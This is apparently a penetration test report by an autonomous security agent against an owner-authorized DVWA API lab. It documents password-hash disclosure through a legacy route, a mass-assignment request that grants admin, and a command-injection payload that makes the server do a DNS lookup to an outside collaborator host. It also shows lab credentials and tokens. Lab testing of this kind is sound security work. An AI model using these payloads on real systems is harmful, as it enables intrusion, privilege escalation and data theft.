# Penetration Test Report — DVWA API Security, All Security Levels

Date: 2026-08-18
Tester: ultron (autonomous offensive-security agent)
Engagement path: engagements/dvwa/api/

## 1. Target & scope

- Target: DVWA (Damn Vulnerable Web Application) on the owner-authorized local XAMPP deployment
- Base URL or endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/
- Module tested: /dvwa/vulnerabilities/api/
- Difficulty levels tested: low, medium, high, impossible
- Authorization: owner-directed testing against the owner’s DVWA lab
- Traffic routing: all HTTP requests sent through the Burp proxy from Kali (`http://[REDACTED_INTERNAL_IP]:8080`); browser traffic was used only for screenshot evidence capture
- Evidence method: browser screenshots, verbatim HTTP Request/Response snippets, Burp Collaborator DNS proof, and live source-code excerpts from the DVWA tree

## 2. Summary

The DVWA API labs were successfully exercised across all four levels during the current retest. The live API runtime was working again, and each level behaved as the lab intended: low exposed password hashes through an older API version, medium allowed privilege escalation through mass assignment, high exposed OS command injection in the health endpoint, and impossible implemented an OAuth-style login and token lifecycle workflow rather than a vulnerability.

Result by level or outcome:
- Low: vulnerable — v1 endpoint discloses password hashes
- Medium: vulnerable — undocumented `level` field enables self-promotion to admin
- High: vulnerable — command injection in health connectivity endpoint confirmed with Burp Collaborator DNS interaction
- Impossible: defensive / objective-complete — login, token validation, and refresh flow automated successfully

Plain-English summary:
- The vulnerable levels show three common API failure modes: legacy version exposure, over-permissive object binding, and direct shell execution.
- The impossible level demonstrates a working credentialed token flow instead of an exploitable weakness.

Overall conclusion:
- The API module is meaningfully vulnerable at low, medium, and high.
- High is the most severe because it exposes server-side command execution.

Overall severity / risk:
- Low: high
- Medium: high
- High: critical
- Impossible: info / defensive path
- Overall: critical

## 3. Methodology

This engagement followed a standard sequence:
1. Confirm authorization and scope
2. Run pre-flight checks
3. Review the live source code for the exact path under test
4. Exercise the documented API flows through the live application
5. Submit exact payloads for each lab objective through the Burp-proxied path
6. Capture proof as:
   - browser screenshots of each API lab page
   - verbatim HTTP Request/Response snippets
   - Burp Collaborator interaction data for out-of-band execution proof
   - source-code excerpts from the live DVWA files
7. Write findings immediately into findings.md and the report

Shared workflow / setup details:
- Verified Kali MCP health and Kali-to-Burp proxying before touching the target.
- Confirmed Burp proxy capture with a canary request before API testing.
- Used direct proxied `curl` requests for API routes and browser screenshots only for evidence capture.
- Noted that an earlier bootstrap failure had existed previously, but the live retest confirmed the API routes were operational for the current assessment.

Representative command pattern:

```bash
curl -sS -x http://[REDACTED_INTERNAL_IP]:8080 -i "http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/api/v1/user/"
```

## 4. Cross-level comparison

| Level | Input location | Real weakness | Result |
|---|---|---|---|
| low | API version in URL | legacy v1 route returns extra sensitive fields | password hashes disclosed |
| medium | JSON body on update route | mass assignment of `level` property | user elevated to admin |
| high | JSON `target` field on health route | unsanitized shell execution | DNS OAST command execution confirmed |
| impossible | credentialed login/token routes | defensive token workflow objective | login, validation, refresh succeeded |

## 5. Detailed findings by difficulty

### 5.1 LOW — Legacy v1 user endpoint exposes password hashes
Plain-English explanation:
- The visible page uses v2, but the older v1 endpoint is still reachable and returns password hashes for all users.

Step-by-step reproduction:
1. Browse to the API lab at low and observe the table is built from the v2 user route.
2. Replace the version in the request path from `/v2/user/` to `/v1/user/`.
3. Send the exact GET request below through the proxy.
4. Observe that each returned record includes a `password` field.

Screenshot
![DVWA API low page](low/evidence/api-page-low.png)

HTTP Request
```http
GET /dvwa/vulnerabilities/api/v1/user/?proof=api-low-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8
...
[{"id":1,"name":"tony","level":0,"password":"1c8bfe8f801d79745c4631d09fff36c82aa37fc4cce4fc946683d7b336b63032"},{"id":2,"name":"morph","level":1,"password":"e5326ba4359f77c2623244acb04f6ac35c4dfca330ebcccdf9b734e5b1df90a8"},{"id":3,"name":"chas","level":1,"password":"a89237fc1f9dd8d424d8b8b98b890dbc4a817bfde59af17c39debcc4a14c21de"}]
```

Why this exchange proves the finding:
- The older version leaks a sensitive field that the normal v2 client flow does not show.

Vulnerable code
```javascript
const url = '.../vulnerabilities/api/v2/user/';
```
```php
public function toArray($version) {
    $array = array (
        "id" => $this->id,
        "name" => $this->name,
        "level" => $this->level,
    );

    if ($version == 1) {
        $array['password'] = $this->password;
    }

    return $array;
}
```

Why it is vulnerable:
- A legacy route remains live and exposes password hashes purely because the client selected an older version number.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\source\low.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\UserController.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\User.php`

Impact
- Credential hashes can be harvested for offline cracking and user-enumeration attacks.

### 5.2 MEDIUM — Mass assignment lets the client self-promote to admin
Plain-English explanation:
- The intended UI updates only a name field, but the backend also honors a hidden `level` property supplied directly by the client.

Step-by-step reproduction:
1. Browse to the API lab at medium.
2. Observe the front-end updates `/v2/user/2` with only `{"name": ...}`.
3. Intercept or recreate the request and add `"level":0` to the JSON body.
4. Send the exact PUT request below.
5. Observe the response now returns user 2 with `level: 0`.

Screenshot
![DVWA API medium page](medium/evidence/api-page-medium.png)

HTTP Request
```http
PUT /dvwa/vulnerabilities/api/v2/user/2?proof=api-medium-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/json
Content-Length: 27
Connection: keep-alive

{"name":"hacked","level":0}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"id":2,"name":"hacked","level":0}
```

Why this exchange proves the finding:
- The server accepted and applied a privileged field that the client workflow was not supposed to control.

Vulnerable code
```javascript
const data = JSON.stringify({name: name});
```
```php
private function validateUpdate($input)
{
    if (! isset($input['name'])) {
        return false;
    }
    return true;
}
...
if (array_key_exists ("level", $input)) {
    $this->data[$id]->level = intval ($input['level']);
}
```

Why it is vulnerable:
- Validation requires only `name`, but the update logic also trusts attacker-supplied `level`, creating a mass-assignment privilege-escalation path.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\source\medium.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\UserController.php`

Impact
- Attackers can elevate privilege or alter protected object attributes via undocumented JSON fields.

### 5.3 HIGH — Health endpoint is vulnerable to command injection
Plain-English explanation:
- The connectivity feature passes attacker-supplied input directly into an OS command.

Step-by-step reproduction:
1. Browse to the API lab at high and review the OpenAPI health routes.
2. Confirm the route accepts a JSON `target` value.
3. First probe with a Linux-style separator (`127.0.0.1; id`) to fingerprint behavior; note it fails on the Windows host.
4. Send the exact Windows-style payload below with `& nslookup <collaborator>`.
5. Observe the API returns `{"status":"OK"}`.
6. Poll Burp Collaborator and observe a DNS hit for the attacker-controlled hostname.

Screenshot
![DVWA API high page](high/evidence/api-page-high.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/api/v2/health/connectivity?proof=api-high-oast-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/json
Content-Length: 76
Connection: keep-alive

{"target":"127.0.0.1 & nslookup wffd5d00oh67g8qo0388qoy9f0lr9g.oastify.com"}
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"status":"OK"}
```

Collaborator interaction
```text
id: wffd5d00oh67g8qo0388qoy9f0lr9g
type: DNS
timestamp: 2026-08-18T12:53:39.043Z
clientIp: 203.117.83.181
queryType: A
```

Why these exchanges prove the finding:
- The exact injected command string is visible in the request, the application reports success only after the chained command path is used, and Burp Collaborator confirms the target environment performed a DNS lookup to the attacker-controlled domain.

Vulnerable code
```php
if (array_key_exists ("target", $input)) {
    $target = $input['target'];

    exec ("ping -c 4 " . $target, $output, $ret_var);
```

Why it is vulnerable:
- User input is concatenated directly into a shell command with no escaping, validation, or use of a safer subprocess API.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\HealthController.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\source\high.php`

Impact
- Arbitrary OS command execution is possible in the web-server context.

### 5.4 IMPOSSIBLE — OAuth-style login, token validation, and refresh flow automate successfully
Plain-English explanation:
- The impossible level is an automation objective rather than a vulnerability. The goal is to operate the credentialed token workflow correctly.

Step-by-step reproduction:
1. Browse to the API lab at impossible and note the documented OAuth-style flow.
2. Send the exact login request below with valid client and user credentials.
3. Capture the returned access token and refresh token.
4. Send the exact `check_token` request with the access token.
5. Send the exact `refresh` request with the refresh token.
6. Observe that the route returns a fresh token pair.

Screenshot
![DVWA API impossible page](impossible/evidence/api-page-impossible.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/api/v2/login/login?proof=api-imp-loginflow-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Authorization: Basic MTQ3MS5kdndhLmRpZ2kubmluamE6QUJpZ0xvbmdTZWNyZXQ=
User-Agent: curl/8.20.0
Accept: */*
Content-Type: application/x-www-form-urlencoded

grant_type=password&username=mrbennett&password=becareful
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8
...
{"access_token":"raPTDP5io07CKIJFRl40GDo6Ojo68wsxGCvr+gsvZuPyOjo6Ojo4bGxiNFdwOUtBWU44M3A2SXpvRzVaZFVoTkV4cFVSQlRnR0dsQ0dnU3RjTnJQb0JxZVl6","refresh_token":"1FD+3L5fL+cYwBfFXJDqkTo6Ojo6gJiU4\/lXg4QgHmMXOjo6Ojp1ZklWQXg3Q3pjVzhRbGtyNWdhbnJiZTdaZE1IZzZFY012dW1QdlpYanF3b2NRVC8rVU1q","token_type":"bearer","expires_in":180}
```

Token check request
```http
POST /dvwa/vulnerabilities/api/v2/login/check_token?proof=api-imp-check-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Content-Type: application/json

{"token":"raPTDP5io07CKIJFRl40GDo6Ojo68wsxGCvr+gsvZuPyOjo6Ojo4bGxiNFdwOUtBWU44M3A2SXpvRzVaZFVoTkV4cFVSQlRnR0dsQ0dnU3RjTnJQb0JxZVl6"}
```

Token check response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"token":"Valid"}
```

Refresh request
```http
POST /dvwa/vulnerabilities/api/v2/login/refresh?proof=api-imp-refresh-20260818b HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Authorization: Basic MTQ3MS5kdndhLmRpZ2kubmluamE6QUJpZ0xvbmdTZWNyZXQ=
Content-Type: application/x-www-form-urlencoded

grant_type=refresh_token&refresh_token=1FD+3L5fL+cYwBfFXJDqkTo6Ojo6gJiU4/lXg4QgHmMXOjo6Ojp1ZklWQXg3Q3pjVzhRbGtyNWdhbnJiZTdaZE1IZzZFY012dW1QdlpYanF3b2NRVC8rVU1q
```

Refresh response
```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8
...
{"access_token":"sAKsGRF6+GF4EttsavCYLTo6Ojo6bwZ6c2JeAayGMjlLOjo6OjpTZlRia0xUcWIxZlZ4b3Mrd0lhQm9MSHV6eXk3a2VuRTJDTVpuVU5pSHF1WENhckRwT21Y","refresh_token":"mf2deCNNxqe\/5r1rDCNQgTo6Ojo6dH6RIhMeFWsPCTpEOjo6OjpZWWg1SjVxell4MDFoeURNdVlIOVhOZ2dlYjJpWFlsR1YwYUlIaWc2MHJENEZyWVlSWEov","token_type":"bearer","expires_in":180}
```

Why these exchanges prove the remediation:
- The route requires the expected client credentials, valid user credentials, then correctly validates and refreshes tokens through the intended workflow.

Relevant code (defensive path)
```php
if ($client_id == "1471.dvwa.digi.ninja" && $client_secret == "ABigLongSecret") {
    ...
    if ($username == "mrbennett" && $password == "becareful") {
        $response['body'] = Login::create_token();
    }
```

Why it is not vulnerable:
- The tested flow behaved as a credentialed token service rather than exposing a direct exploit path.

File/path reference
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\src\LoginController.php`
- `D:\xampp\htdocs\dvwa\vulnerabilities\api\source\impossible.php`

Impact
- Positive control: the intended automation workflow is functional.

## 6. Root cause across the vulnerable levels

The vulnerable API levels fail for different reasons, but all three reflect the same broader design problem: server-side trust boundaries are weaker than the client suggests.
- Low keeps a legacy version alive that exposes more sensitive data than the current route.
- Medium accepts privileged object properties that should never be client-controlled.
- High forwards attacker input into a shell command instead of using a safe internal API.

In each case, the server honors input or route selection that should have been constrained at the backend.

## 7. Remediation plan

### Priority 1 — remove dangerous server trust decisions
- Retire legacy API versions that expose excess data.
- Use strict allowlist schemas for update operations.
- Remove all shell execution from API request handlers.

### Priority 2 — align backend behavior with the visible client contract
- Ensure the server accepts only the properties the front-end is meant to send.
- Prevent older versions from returning fields that are no longer safe to expose.

### Priority 3 — keep the defensive impossible workflow as the model
- Require explicit client authentication and valid user credentials for token issuance.
- Keep token validation and refresh server-side and narrow in scope.

## 8. Evidence index

- [low/findings.md](low/findings.md)
- [low/evidence/api-page-low.png](low/evidence/api-page-low.png)
- [medium/findings.md](medium/findings.md)
- [medium/evidence/api-page-medium.png](medium/evidence/api-page-medium.png)
- [high/findings.md](high/findings.md)
- [high/evidence/api-page-high.png](high/evidence/api-page-high.png)
- [impossible/findings.md](impossible/findings.md)
- [impossible/evidence/api-page-impossible.png](impossible/evidence/api-page-impossible.png)

## 9. Conclusion

The current live DVWA API deployment is testable and vulnerable at low, medium, and high. The most serious issue is high-level command injection with verified out-of-band execution. Low and medium also demonstrate realistic API risks: legacy-version data leakage and mass assignment. The impossible level met its objective as a functional OAuth-style automation exercise rather than an exploit target.
